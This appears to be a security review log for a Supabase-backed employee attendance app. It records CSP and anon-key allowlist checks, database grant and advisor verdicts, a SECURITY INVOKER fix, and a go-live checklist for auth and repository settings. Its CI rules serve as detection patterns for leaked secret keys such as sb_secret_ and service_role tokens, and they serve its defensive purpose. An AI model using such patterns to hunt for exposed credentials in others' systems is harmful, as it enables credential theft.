- `db.attack.test.js` now uses the harness's own identities (`addUser({ jwtEmail, emailVerified })`). My stop-gap `auth.identities` table and `addIdentity` helper are gone.
- `date_locked` was added to the contract codes list.
- No todo markers remain in `db.attack.test.js` or `ci.attack.test.js`.

**What is still open:**
- P2B-04 at setup.
- Manual items from THREAT_MODEL and README F-12/F-14 settings, such as Supabase Auth toggles and repo settings. These can't be checked from the repo.
- F-05's concurrency, which is verified by reading the code only.

**Maintenance note:**
- A supabase-js upgrade may change the two pinned imports. F-07b will then fail, on purpose. Update `SCRIPT_SRC` in `frontend.attack.test.js` together with both CSPs.

## Order S-01 (2026-12-14): project host known, key and CSP-host checks enforced

**F-07c is enforced (P2B-04 closed).**
- In both CSPs (the `index.html` meta tag and `_headers`), every `connect-src` source must be an https or wss URL with no wildcard.
- Each source's host must equal the host of `SUPABASE_URL` in `js/config.js`, so the CSP and the config cannot drift apart.
- A simulation on a repo copy showed it fails when `_headers` keeps the wildcard, and when the meta tag names another project.

**CI-01b is now an allowlist** for `SUPABASE_ANON_KEY`. Accepted:
- the exact placeholder;
- a JWT whose role is `anon`;
- `sb_publishable_` followed by 20 or more URL-safe characters.

Everything else is refused, including `sb_secret_` keys, `service_role` JWTs and `authenticated` JWTs. `SUPABASE_URL` must be the placeholder or `https://<ref>.supabase.co`. The code (comments excluded) must not mention `sb_secret_` or `service_role`.

**CI-01b2 self-check** confirms the allowlist refuses:
- `sb_secret_` keys and `service_role` JWTs;
- `authenticated` and role-less JWTs, and malformed JWTs;
- an empty or too-short publishable key, and keys with leading or trailing whitespace;
- the URL placeholder used as a key, and empty or null values.

**Live values (public by design):** project `vthxvazuzshcetnjihxy.supabase.co` and an `sb_publishable_` key in `js/config.js`. CI-01 confirms that no secret key, non-anon JWT or password-bearing DB URL appears anywhere in the repo.

**Full `npm test`: 365 tests, 365 pass, 0 fail, 0 todo.**

## Order S-02 (2026-12-14): live database review and owner's sign-in checklist

**Live grants** (from the master's MCP output; the fingerprint matches PGlite in all 9 sections):
- anon can run `ping()` only.
- authenticated can SELECT on `profiles` and `status_codes`, run the 11 RPCs plus `private.can_see` and `private.my_id`, and use schema `private`.

These match what the suites test, and are least privilege:
- the two private helpers are there because the RLS policies on `profiles` call them;
- `private` is not exposed through the API (checklist step 6).

### Security advisor verdicts

| # | Advisor item | Verdict | Reason |
|---|---|---|---|
| 1 | INFO `rls_enabled_no_policy` on `private.rate_log`, `public.attendance`, `public.attendance_audit` | **Accept** | No policy means deny-all for API roles. These tables have no grants to anon or authenticated, and are reached only through the RPCs. That is the design (CONTRACT, P-tests). |
| 2 | WARN `anon_security_definer_function_executable`: `public.ping()` | **Fixed (B-02, S-03)** | `ping` reads nothing, so it needs no owner rights. As SECURITY INVOKER, anon runs no definer code at all, and a future edit to `ping` can't grow into an escalation. |
| 3 | WARN `authenticated_security_definer_function_executable`: 11 RPCs | **Accept** | The RPCs are the API. Each one has `search_path=''`, its own role check, `not_registered`/`inactive` for strangers (I-08) and a rate limit, as the DB suites test. Making them invoker would need table grants and RLS for writes, a bigger attack surface. |
| 4 | WARN `auth_leaked_password_protection` disabled | **Accept (not applicable)** | Passwords are never used: the Email provider is turned off (checklist step 1). The check only covers password sign-ups. It will keep showing; do not chase it. |

**Change for Backend (item 2)**, at `supabase/schema.sql:190`, as one line:

```sql
language sql stable security invoker set search_path = '' as $$ select 'ok'::text $$;
```

The only change is `security definer` → `security invoker`. Re-applying the schema is enough, because `create or replace` updates the live function in place.

**Tester:** `tests/db/security.test.js:90` requires every RPC to be SECURITY DEFINER. Exempt `ping` there.

**Proof:** `security/db.attack.test.js` A-01 checks:
- anon's `ping` returns `ok`;
- no function in `public` or `private` that anon can run is SECURITY DEFINER.

A-01 stays a todo until Backend's change lands. Then remove the marker.

### Owner's checklist: Supabase and Google settings before go-live

These are dashboard-only; the MCP and the repo can't set them. Do them in this order.

**1. Supabase › Authentication › Sign In / Providers › Auth Providers**
- **Email:** disable it.
- **Phone:** keep it disabled.
- Every other provider except Google must stay disabled.

**2. Same page › Google:** enabled, with the Client ID and Client Secret from Google Cloud.
- Leave **Skip nonce checks** off.
- Leave **Allow users without an email** off, where it is shown.

**3. Same page › User Signups**
- **Allow anonymous sign-ins:** off. An anonymous user is `authenticated`, so they could call every RPC; today the RPCs answer `not_registered`, so this is defence in depth.
- **Allow manual linking:** off. Linking another identity to an account would undermine F-01's verified-Google-identity rule.
- **Allow new users to sign up:** keep **on**. A new employee's first Google sign-in creates their Auth user. Access is still decided by `profiles` through `link_profile`; turning signups off would lock out new employees, not strangers.

**4. Supabase › Authentication › URL Configuration**
- **Site URL:** `https://ippe-attendance.pages.dev`
- **Redirect URLs:** add exactly these two, with no wildcards:
  - `https://ippe-attendance.pages.dev/`
  - `http://localhost:5173/`

Why exact URLs:
- `js/app.js:45` sends `redirectTo: location.origin + location.pathname`, and the app is served at `/`, so these are the exact strings it sends.
- A wildcard such as `https://*.pages.dev/**` would match every Cloudflare Pages site, including other people's.
- A wildcard such as `https://*.ippe-attendance.pages.dev/**` would match every preview deployment.
- PKCE limits the damage, but there's no reason to allow more.

If the browser lands on the Site URL instead of the page you started on, the entry doesn't match character for character (check the trailing `/`).

After go-live, remove `http://localhost:5173/` (F-12), or do local work in a separate free dev project.

**5. Google Cloud Console › APIs & Services**
- **Credentials › OAuth client (Web):** add `https://vthxvazuzshcetnjihxy.supabase.co/auth/v1/callback` under Authorized redirect URIs, and nothing else.
- **OAuth consent screen › Audience:**
  - If every employee signs in with a company Google Workspace account, choose user type **Internal**. Google then refuses everyone outside the company domain.
  - Otherwise, choose **External** and **Publish app** (status "In production"). In "Testing" mode only listed test users can sign in, at most 100, which is fewer than the 120 employees. With only openid, email and profile scopes, publishing needs no Google verification.

**6. Supabase › Project Settings › Data API › Exposed schemas:** only `public` (plus `graphql_public` if it is listed). Never add `private`; its helpers are meant to be reachable only from inside the RPCs and policies.

**7. Supabase › Database › Extensions:** if `pg_graphql` is enabled and unused, disable it. It offers a second API over the same grants; it is safe today, but it is one surface fewer. This step is optional.

**8. Supabase › Project Settings › Database › SSL Configuration:** turn on **Enforce SSL on incoming connections**. Also keep the database password only in the GitHub `production` environment secret (CONTRACT §12).

**9. Supabase › Authentication › Attack Protection:** leave leaked-password protection as it is (advisor item 4 is not applicable). CAPTCHA is not needed, because Google handles the sign-in.

**10. GitHub repository settings (F-14 / G-19):**
- **Code security:** secret scanning and push protection on.
- **Actions › General:**
  - Workflow permissions: **Read repository contents**;
  - **Allow GitHub Actions to create and approve pull requests:** off;
  - Fork pull request workflows: **Require approval for all outside collaborators**.

**11. After go-live:** sign in once as the first HR to link that profile. Then re-run the Security Advisor and expect only items 1, 3 and 4, all accepted above.

## Order S-03 (2026-12-14): A-01 enforced

- **Advisor item 2 is fixed in the repo:**
  - Backend's B-02 made `ping()` SECURITY INVOKER (`supabase/schema.sql:190`).
  - Tester's T-01 exempts `ping` from the "every RPC is SECURITY DEFINER" check.
  - A-01 is now a hard test, with no todo, so a revert to SECURITY DEFINER, or any new definer function anon can run, fails the build.
- **Full `npm test`:** exit code 0; 366 tests, 366 pass, 0 fail, 0 todo, 0 skipped.
- **Live database:** gets the change when the master re-applies the schema. Afterwards the Security Advisor should show only items 1, 3 and 4, all accepted.
